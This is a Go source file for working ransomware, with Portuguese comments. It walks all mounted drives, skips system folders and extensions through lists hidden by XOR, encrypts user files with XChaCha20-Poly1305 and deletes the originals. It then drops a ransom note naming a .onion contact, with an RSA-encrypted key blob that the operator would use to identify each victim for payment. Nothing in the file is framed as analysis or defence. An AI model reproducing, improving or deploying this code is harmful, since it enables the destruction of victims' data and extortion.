package main

import (
	crand "crypto/rand"
	"crypto/rsa"
	"crypto/sha256"
	"crypto/x509"
	"encoding/base64"
	"encoding/binary"
	"encoding/hex"
	"encoding/pem"
	"fmt"
	"io"
	"io/fs"
	"math/rand/v2"
	"os"
	"path/filepath"
	"runtime"
	"strings"
	"sync"
	"sync/atomic"
	"time"
	"unsafe"

	"github.com/shirou/gopsutil/disk"
	"golang.org/x/crypto/argon2"
	"golang.org/x/crypto/chacha20poly1305"

	_ "embed"
)

//go:embed public_key.pem
var publicKeyPEM []byte

var (
	embeddedPackerKey string
	embeddedContact   string
)

const (
	saltSize   = 16
	nonceSize  = chacha20poly1305.NonceSizeX
	tagSize    = chacha20poly1305.Overhead
	headerSize = saltSize + nonceSize + 8 + 4 + 1 + 3

	flagPartial = 1 << 0

	chunkThreshold   = 8 << 20
	partialThreshold = 16 << 20
	partialMin       = 4 << 20
	partialMax       = 64 << 20
	partialRatio     = 4

	hddChunkSize  = 256 << 10
	nvmeChunkSize = 2 << 20

	txtFilePath = "README_RESTORE.txt"
	maxDepth    = 32
	xorKey      = 0x5A
	blobVersion = 1
)

var chunkSize = nvmeChunkSize
var bufPool *sync.Pool

var blacklistDirsWindows = obfuscateStrings([]string{
	"appdata", "application data", "boot", "google", "mozilla", "program files", "program files (x86)",
	"programdata", "system volume information", "tor browser", "windows.old", "intel", "msocache",
	"perflogs", "x64dbg", "public", "all users", "default", "$recycle.bin", "config.msi",
	"$windows.~bt", "$windows.~ws", "steam", "steamapps", "windows", "temp", "$winreagent",
})

var blacklistDirsUnix = obfuscateStrings([]string{
	"/etc", "/bin", "/sbin", "/usr", "/var", "/boot", "/dev", "/lib", "/lib64", "/proc", "/sys",
	"/root", "/tmp", "/run",
})

var blacklistExtensions = obfuscateStrings([]string{
	".386", ".adv", ".ani", ".bat", ".bin", ".cab", ".cmd", ".com", ".cpl", ".cur", ".deskthemepack",
	".diagcab", ".diagcfg", ".diagpkg", ".dll", ".drv", ".exe", ".hlp", ".icl", ".icns", ".ico",
	".ics", ".idx", ".ldf", ".lnk", ".mod", ".mpa", ".msc", ".msp", ".msstyles", ".msu", ".nls",
	".nomedia", ".ocx", ".prf", ".ps1", ".rom", ".rtp", ".scr", ".shs", ".spl", ".sys", ".theme",
	".themepack", ".wpx", ".lock", ".key", ".hta", ".msi", ".pdb", ".txt",
})

func init() {
	tuneChunkSize()
	bufPool = &sync.Pool{
		New: func() any {
			b := make([]byte, chunkSize)
			return &b
		},
	}
}

func obfuscateStrings(strs []string) []string {
	out := make([]string, len(strs))
	for i, s := range strs {
		b := make([]byte, len(s))
		for j := range s {
			b[j] = s[j] ^ xorKey
		}
		out[i] = string(b)
	}
	return out
}

func deobfuscateString(s string) string {
	b := make([]byte, len(s))
	for i := range s {
		b[i] = s[i] ^ xorKey
	}
	return string(b)
}

func tuneChunkSize() {
	parts, err := disk.Partitions(true)
	if err != nil {
		chunkSize = nvmeChunkSize
		return
	}
	hdd := false
	for _, p := range parts {
		d := strings.ToLower(p.Device)
		if strings.Contains(d, "sd") && !strings.Contains(d, "nvme") {
			hdd = true
			break
		}
	}
	if hdd {
		chunkSize = hddChunkSize
	} else {
		chunkSize = nvmeChunkSize
	}
}

// ======================= memory helpers =======================

func memclr(b []byte) {
	for i := range b {
		b[i] = 0
	}
	runtime.KeepAlive(b)
}

func lockMemory(b []byte) func() {
	if len(b) == 0 {
		return func() {}
	}
	ptr := unsafe.Pointer(&b[0])
	size := uintptr(len(b))
	if err := mlock(ptr, size); err != nil {
		return func() {
			memclr(b)
		}
	}
	return func() {
		_ = munlock(ptr, size)
		memclr(b)
	}
}

// ======================= RSA blob =======================

func parseRSAPublicKey(pemBytes []byte) (*rsa.PublicKey, error) {
	block, _ := pem.Decode(pemBytes)
	if block == nil {
		return nil, fmt.Errorf("failed to decode public key PEM")
	}
	pub, err := x509.ParsePKIXPublicKey(block.Bytes)
	if err != nil {
		return nil, fmt.Errorf("failed to parse public key: %w", err)
	}
	rsaPub, ok := pub.(*rsa.PublicKey)
	if !ok {
		return nil, fmt.Errorf("public key is not RSA")
	}
	return rsaPub, nil
}

// buildRSAConfig monta o blob cifrado com RSA-OAEP contendo a packerKey
// e metadados para o operador localizar a vítima no DB offline.
//
// Formato do plaintext (versionado):
//
//	[version 1B][fileID 16B][hostnameLen 2B][hostname NB][timestamp 8B][packerKey NB]
//
// O fileID é SHA-256(packerKey||hostname||mountpoint)[:16], igual ao usado no txt.
// O timestamp permite ao operador descartar blobs antigos.
func buildRSAConfig(pub *rsa.PublicKey, packerKey []byte, hostname, fileIDHex string) (string, error) {
	fileID, err := hex.DecodeString(fileIDHex)
	if err != nil || len(fileID) != 16 {
		return "", fmt.Errorf("invalid fileID")
	}
	host := []byte(hostname)
	if len(host) > 0xFFFF {
		host = host[:0xFFFF]
	}
	ts := time.Now().Unix()

	buf := make([]byte, 0, 1+16+2+len(host)+8+len(packerKey))
	buf = append(buf, byte(blobVersion))
	buf = append(buf, fileID...)
	var hl [2]byte
	binary.BigEndian.PutUint16(hl[:], uint16(len(host)))
	buf = append(buf, hl[:]...)
	buf = append(buf, host...)
	var tsb [8]byte
	binary.BigEndian.PutUint64(tsb[:], uint64(ts))
	buf = append(buf, tsb[:]...)
	buf = append(buf, packerKey...)

	ct, err := rsa.EncryptOAEP(sha256.New(), crand.Reader, pub, buf, nil)
	memclr(buf)
	if err != nil {
		return "", fmt.Errorf("RSA encrypt: %w", err)
	}
	return base64.StdEncoding.EncodeToString(ct), nil
}

// ======================= Pool =======================

type Pool struct {
	jobs   chan func() error
	wg     sync.WaitGroup
	err    atomic.Pointer[error]
	closed atomic.Bool
}

func NewPool(workers, queue int) *Pool {
	if workers < 1 {
		workers = 1
	}
	if queue < 0 {
		queue = 0
	}
	p := &Pool{jobs: make(chan func() error, queue)}
	p.wg.Add(workers)
	for i := 0; i < workers; i++ {
		go func() {
			defer p.wg.Done()
			for j := range p.jobs {
				if e := j(); e != nil {
					p.err.CompareAndSwap(nil, &e)
				}
			}
		}()
	}
	return p
}

func (p *Pool) Submit(j func() error) {
	if p.closed.Load() {
		return
	}
	p.jobs <- j
}

func (p *Pool) Close() error {
	if p.closed.CompareAndSwap(false, true) {
		close(p.jobs)
	}
	p.wg.Wait()
	if e := p.err.Load(); e != nil {
		return *e
	}
	return nil
}

// ======================= Formato =======================

func computeEncLen(size int64) (int64, bool) {
	if size <= partialThreshold {
		return size, false
	}
	n := size / partialRatio
	if n < partialMin {
		n = partialMin
	}
	if n > partialMax {
		n = partialMax
	}
	if n > size {
		n = size
	}
	return n, true
}

func setNonce(dst, base []byte, idx uint64) {
	copy(dst, base)
	binary.LittleEndian.PutUint64(dst[nonceSize-8:], idx)
}

func makeAAD(idx uint64, origSize int64, cs uint32, flags byte) []byte {
	aad := make([]byte, 22)
	binary.LittleEndian.PutUint64(aad[0:8], idx)
	binary.LittleEndian.PutUint64(aad[8:16], uint64(origSize))
	binary.LittleEndian.PutUint32(aad[16:20], cs)
	aad[20] = flags
	aad[21] = 0
	return aad
}

func writeHeader(hdr []byte, salt, baseNonce []byte, origSize int64, cs uint32, flags byte) {
	copy(hdr[:saltSize], salt)
	copy(hdr[saltSize:saltSize+nonceSize], baseNonce)
	binary.LittleEndian.PutUint64(hdr[saltSize+nonceSize:], uint64(origSize))
	binary.LittleEndian.PutUint32(hdr[saltSize+nonceSize+8:], cs)
	hdr[saltSize+nonceSize+12] = flags
	hdr[saltSize+nonceSize+13] = 0
	hdr[saltSize+nonceSize+14] = 0
	hdr[saltSize+nonceSize+15] = 0
}

func deriveKey(packerKey, salt []byte) []byte {
	return argon2.IDKey(packerKey, salt, 3, 64*1024, 4, 32)
}

// ======================= Cifragem =======================

func EncryptFileSequential(filePath string, packerKey []byte, ext string) error {
	in, err := os.Open(filePath)
	if err != nil {
		return err
	}
	defer in.Close()

	info, err := in.Stat()
	if err != nil {
		return err
	}
	size := info.Size()

	outputFile := strings.TrimSuffix(filePath, filepath.Ext(filePath)) +
		strings.ToLower(filepath.Ext(filePath)) + ext

	out, err := os.OpenFile(outputFile, os.O_CREATE|os.O_WRONLY|os.O_TRUNC, 0644)
	if err != nil {
		return err
	}

	salt := make([]byte, saltSize)
	if _, err := crand.Read(salt); err != nil {
		out.Close()
		os.Remove(outputFile)
		return err
	}
	baseNonce := make([]byte, nonceSize)
	if _, err := crand.Read(baseNonce); err != nil {
		out.Close()
		os.Remove(outputFile)
		return err
	}

	encLen, partial := computeEncLen(size)
	var flags byte
	if partial {
		flags |= flagPartial
	}
	cs := uint32(chunkSize)

	hdr := make([]byte, headerSize)
	writeHeader(hdr, salt, baseNonce, size, cs, flags)
	if _, err := out.Write(hdr); err != nil {
		out.Close()
		os.Remove(outputFile)
		return err
	}

	if size == 0 {
		out.Sync()
		out.Close()
		return os.Remove(filePath)
	}

	key := deriveKey(packerKey, salt)
	unlock := lockMemory(key)
	defer unlock()

	aead, err := chacha20poly1305.NewX(key)
	if err != nil {
		out.Close()
		os.Remove(outputFile)
		return err
	}

	bp := bufPool.Get().(*[]byte)
	buf := (*bp)[:chunkSize]
	defer bufPool.Put(bp)

	remaining := encLen
	var idx uint64
	for remaining > 0 {
		n := int64(chunkSize)
		if n > remaining {
			n = remaining
		}
		if _, err := io.ReadFull(in, buf[:n]); err != nil && err != io.EOF {
			out.Close()
			os.Remove(outputFile)
			return err
		}
		nonce := make([]byte, nonceSize)
		setNonce(nonce, baseNonce, idx)
		ct := aead.Seal(nil, nonce, buf[:n], makeAAD(idx, size, cs, flags))
		if _, err := out.Write(ct); err != nil {
			out.Close()
			os.Remove(outputFile)
			return err
		}
		remaining -= n
		idx++
	}

	if partial {
		remaining := size - encLen
		for remaining > 0 {
			n := int64(chunkSize)
			if n > remaining {
				n = remaining
			}
			if _, err := io.ReadFull(in, buf[:n]); err != nil && err != io.EOF {
				out.Close()
				os.Remove(outputFile)
				return err
			}
			if _, err := out.Write(buf[:n]); err != nil {
				out.Close()
				os.Remove(outputFile)
				return err
			}
			remaining -= n
		}
	}

	if err := out.Sync(); err != nil {
		out.Close()
		return err
	}
	if err := out.Close(); err != nil {
		return err
	}
	return os.Remove(filePath)
}

func EncryptFileWithPool(pool *Pool, filePath string, packerKey []byte, ext string) error {
	in, err := os.Open(filePath)
	if err != nil {
		return err
	}
	defer in.Close()

	info, err := in.Stat()
	if err != nil {
		return err
	}
	size := info.Size()

	outputFile := strings.TrimSuffix(filePath, filepath.Ext(filePath)) +
		strings.ToLower(filepath.Ext(filePath)) + ext

	out, err := os.OpenFile(outputFile, os.O_CREATE|os.O_WRONLY|os.O_TRUNC, 0644)
	if err != nil {
		return err
	}

	salt := make([]byte, saltSize)
	if _, err := crand.Read(salt); err != nil {
		out.Close()
		os.Remove(outputFile)
		return err
	}
	baseNonce := make([]byte, nonceSize)
	if _, err := crand.Read(baseNonce); err != nil {
		out.Close()
		os.Remove(outputFile)
		return err
	}

	encLen, partial := computeEncLen(size)
	var flags byte
	if partial {
		flags |= flagPartial
	}
	cs := uint32(chunkSize)

	hdr := make([]byte, headerSize)
	writeHeader(hdr, salt, baseNonce, size, cs, flags)
	if _, err := out.Write(hdr); err != nil {
		out.Close()
		os.Remove(outputFile)
		return err
	}

	if size == 0 {
		out.Sync()
		out.Close()
		return os.Remove(filePath)
	}

	key := deriveKey(packerKey, salt)
	unlock := lockMemory(key)
	defer unlock()

	aead, err := chacha20poly1305.NewX(key)
	if err != nil {
		out.Close()
		os.Remove(outputFile)
		return err
	}

	hdrLen := int64(headerSize)
	nChunks := (encLen + int64(chunkSize) - 1) / int64(chunkSize)

	for i := int64(0); i < nChunks; i++ {
		i := i
		pool.Submit(func() error {
			off := i * int64(chunkSize)
			want := int64(chunkSize)
			if off+want > encLen {
				want = encLen - off
			}
			bp := bufPool.Get().(*[]byte)
			buf := (*bp)[:want]
			defer bufPool.Put(bp)

			if _, err := in.ReadAt(buf, off); err != nil && err != io.EOF {
				return err
			}
			nonce := make([]byte, nonceSize)
			setNonce(nonce, baseNonce, uint64(i))
			ct := aead.Seal(nil, nonce, buf, makeAAD(uint64(i), size, cs, flags))
			_, err := out.WriteAt(ct, hdrLen+off+i*int64(tagSize))
			return err
		})
	}

	if err := pool.Close(); err != nil {
		out.Close()
		os.Remove(outputFile)
		return err
	}

	if partial {
		remaining := size - encLen
		if _, err := in.Seek(encLen, io.SeekStart); err != nil {
			out.Close()
			os.Remove(outputFile)
			return err
		}
		if _, err := out.Seek(hdrLen+encLen+nChunks*int64(tagSize), io.SeekStart); err != nil {
			out.Close()
			os.Remove(outputFile)
			return err
		}
		bp := bufPool.Get().(*[]byte)
		buf := (*bp)[:chunkSize]
		defer bufPool.Put(bp)
		for remaining > 0 {
			n := int64(chunkSize)
			if n > remaining {
				n = remaining
			}
			if _, err := io.ReadFull(in, buf[:n]); err != nil && err != io.EOF {
				out.Close()
				os.Remove(outputFile)
				return err
			}
			if _, err := out.Write(buf[:n]); err != nil {
				out.Close()
				os.Remove(outputFile)
				return err
			}
			remaining -= n
		}
	}

	if err := out.Sync(); err != nil {
		out.Close()
		return err
	}
	if err := out.Close(); err != nil {
		return err
	}
	return os.Remove(filePath)
}

// ======================= Descoberta =======================

func countFiles(root string) int {
	n := 0
	filepath.WalkDir(root, func(path string, d fs.DirEntry, err error) error {
		if err != nil || d.IsDir() {
			return nil
		}
		ext := strings.ToLower(filepath.Ext(path))
		for _, x := range blacklistExtensions {
			if ext == deobfuscateString(x) {
				return nil
			}
		}
		n++
		return nil
	})
	return n
}

func updateProgress(done, total int) {
	const w = 50
	if total == 0 {
		return
	}
	p := float64(done) / float64(total) * 100
	f := int(float64(w) * (float64(done) / float64(total)))
	if f > w {
		f = w
	}
	bar := strings.Repeat("█", f) + strings.Repeat(" ", w-f)
	fmt.Printf("\rProgress: [%s] %.2f%% (%d/%d)", bar, p, done, total)
	if done == total {
		fmt.Println()
	}
}

func hasFreeSpace(dir string, need int64) bool {
	u, err := disk.Usage(dir)
	if err != nil {
		return true
	}
	return int64(u.Free) >= need
}

func encryptOneFile(filePool *Pool, filePath string, packerKey []byte, ext string, progressChan chan int) {
	filePool.Submit(func() error {
		info, err := os.Stat(filePath)
		if err != nil {
			return err
		}
		if !hasFreeSpace(filepath.Dir(filePath), info.Size()) {
			return nil
		}
		if info.Size() >= chunkThreshold {
			chunkPool := NewPool(runtime.NumCPU(), runtime.NumCPU())
			if err := EncryptFileWithPool(chunkPool, filePath, packerKey, ext); err != nil {
				return err
			}
		} else {
			if err := EncryptFileSequential(filePath, packerKey, ext); err != nil {
				return err
			}
		}
		select {
		case progressChan <- 1:
		default:
		}
		return nil
	})
}

func walkAndEncrypt(filePool *Pool, root string, packerKey []byte, ext string, progressChan chan int) {
	var blacklist []string
	if runtime.GOOS == "windows" {
		blacklist = blacklistDirsWindows
	} else {
		blacklist = blacklistDirsUnix
	}
	rootLower := strings.ToLower(root)
	for _, ex := range blacklist {
		d := deobfuscateString(ex)
		if strings.HasPrefix(rootLower, d) || strings.Contains(rootLower, "/"+d+"/") {
			return
		}
	}

	var walk func(dir string, depth int)
	walk = func(dir string, depth int) {
		if depth > maxDepth {
			return
		}
		entries, err := os.ReadDir(dir)
		if err != nil {
			return
		}
		for _, e := range entries {
			p := filepath.Join(dir, e.Name())
			if e.IsDir() {
				walk(p, depth+1)
				continue
			}
			if strings.EqualFold(filepath.Base(p), txtFilePath) {
				continue
			}
			extLower := strings.ToLower(filepath.Ext(p))
			skip := false
			for _, x := range blacklistExtensions {
				if extLower == deobfuscateString(x) {
					skip = true
					break
				}
			}
			if skip {
				continue
			}
			encryptOneFile(filePool, p, packerKey, ext, progressChan)
		}
	}
	walk(root, 0)
}

// ======================= FILE-ID / README =======================

func computeFileID(packerKey []byte, hostname, mountpoint string) string {
	h := sha256.New()
	h.Write(packerKey)
	h.Write([]byte(hostname))
	h.Write([]byte(mountpoint))
	sum := h.Sum(nil)
	return hex.EncodeToString(sum[:16])
}

func contactURL() string {
	if embeddedContact != "" {
		return embeddedContact
	}
	return "http://your-contact.onion/decrypt"
}

func buildReadme(fileID, rsaBlob string) string {
	return fmt.Sprintf(
		"=== RECOVERY INSTRUCTIONS ===\n\n"+
			"Your files have been encrypted with a unique key.\n"+
			"The key is NOT stored in plaintext on your machine.\n"+
			"It is encrypted below with the operator's public key.\n\n"+
			"To recover your files:\n"+
			"1. Contact: %s\n"+
			"2. Send your FILE-ID: %s\n"+
			"3. If asked, send the RSA-BLOB line below.\n\n"+
			"You will receive a decryptor bound to your FILE-ID after payment.\n\n"+
			"Do NOT delete this file. Do NOT rename encrypted files.\n"+
			"Do NOT shut down the machine.\n\n"+
			"FILE-ID: %s\n"+
			"RSA-BLOB: %s\n",
		contactURL(), fileID, fileID, rsaBlob,
	)
}

// ======================= Key acquisition =======================

func readKeyFromStdin() []byte {
	stat, err := os.Stdin.Stat()
	if err != nil {
		return nil
	}
	if (stat.Mode() & os.ModeCharDevice) != 0 {
		return nil
	}
	raw := make([]byte, 128)
	unlockRaw := lockMemory(raw)
	defer unlockRaw()
	n, _ := os.Stdin.Read(raw)
	if n == 0 {
		return nil
	}
	line := strings.TrimSpace(string(raw[:n]))
	b, err := hex.DecodeString(line)
	if err != nil || len(b) < 16 {
		return nil
	}
	return b
}

func resolvePackerKey() []byte {
	if b := readKeyFromStdin(); b != nil {
		return b
	}
	if embeddedPackerKey != "" {
		if b, err := hex.DecodeString(embeddedPackerKey); err == nil && len(b) >= 16 {
			return b
		}
	}
	if len(os.Args) >= 2 {
		b, err := hex.DecodeString(os.Args[1])
		if err == nil && len(b) >= 16 {
			fmt.Fprintln(os.Stderr, "[warn] packer key via argv — visible in process list")
			return b
		}
	}
	return nil
}

// ======================= main =======================

func main() {
	packerKey := resolvePackerKey()
	if packerKey == nil {
		fmt.Println("Missing packer key (stdin, embedded, or argv)")
		os.Exit(1)
	}
	unlockKey := lockMemory(packerKey)
	defer unlockKey()

	rsaPub, err := parseRSAPublicKey(publicKeyPEM)
	if err != nil {
		fmt.Println("Failed to parse public key:", err)
		os.Exit(1)
	}

	mounts, err := diskhd()
	if err != nil || len(mounts) == 0 {
		fmt.Println("No mount points found")
		os.Exit(1)
	}

	ext := randomExt()

	total := 0
	for _, m := range mounts {
		total += countFiles(m)
	}
	progressChan := make(chan int, total+1)
	go func() {
		done := 0
		for range progressChan {
			done++
			updateProgress(done, total)
		}
	}()

	hostname, _ := os.Hostname()

	for _, m := range mounts {
		fileID := computeFileID(packerKey, hostname, m)
		blob, err := buildRSAConfig(rsaPub, packerKey, hostname, fileID)
		if err != nil {
			fmt.Printf("Warning: RSA blob failed for %s: %v\n", m, err)
			continue
		}
		_ = os.WriteFile(filepath.Join(m, txtFilePath), []byte(buildReadme(fileID, blob)), 0644)
	}

	workers := runtime.NumCPU()
	filePool := NewPool(workers, workers*2)

	for _, m := range mounts {
		walkAndEncrypt(filePool, m, packerKey, ext, progressChan)
	}

	if err := filePool.Close(); err != nil {
		fmt.Printf("\nWarning: some files failed (first: %v)\n", err)
	}
	close(progressChan)
}

func diskhd() ([]string, error) {
	parts, err := disk.Partitions(true)
	if err != nil {
		return nil, err
	}
	out := make([]string, 0, len(parts))
	for _, p := range parts {
		out = append(out, p.Mountpoint)
	}
	return out, nil
}

func randomExt() string {
	exts := []string{".xyzx", ".encr", ".lockd", ".cryptx", ".rnsm"}
	return exts[rand.IntN(len(exts))]
}
